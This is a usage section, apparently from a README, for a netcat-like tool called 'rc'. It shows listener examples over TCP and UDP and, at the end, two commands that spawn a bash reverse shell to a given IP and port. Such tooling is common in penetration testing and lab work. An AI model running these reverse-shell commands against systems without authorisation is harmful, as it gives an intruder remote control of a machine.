Usage
------------------------
```
rc [FLAGS] [OPTIONS]
```

Usage Examples
------------------------

Show the help 
```
rc --help
```

### Listen to port 55660 on localhost
```
rc -lp 55660
```
```
-l : Listen Mode
-p : Only specify port, defaults ip to localhost
```

### Listen to port 55660 on localhost with builtin command history :
```
rc -lHp 55660
```
```
-l : Listen Mode
-p : Only specify port, defaults ip to localhost
-H : Enables command history
```

### Listen to port 55660 on localhost with stty command history :
```
stty cbreak -echo && rc -lp 55660
```
```
-l : Listen Mode
-p : Only specify port, defaults ip to localhost
```

### Listen to port 55660 on localhost udp :
```
rc -lup 55660
```
```
-l : Listen Mode
-u : Udp Mode
-p : Only specify port, defaults ip to localhost
```

### Listen to port 55660 on specified ip (192.168.1.10) :
```
rc -l 192.168.1.10 55660
```
```
-l : Listen Mode
[ip] [port]
```

### Create a bash reverse shell listening on port 55660 on localhost:
```
rc -p 55660 -r bash
```
```
-p : Only specify port, defaults ip to localhost
-r : Shell specification
```

### Create a bash reverse shell listening on port 55660 on specified ip (192.168.1.10):
```
rc 192.168.1.10 55660 -r bash
```
```
[ip] [port]
-r : Shell specification
```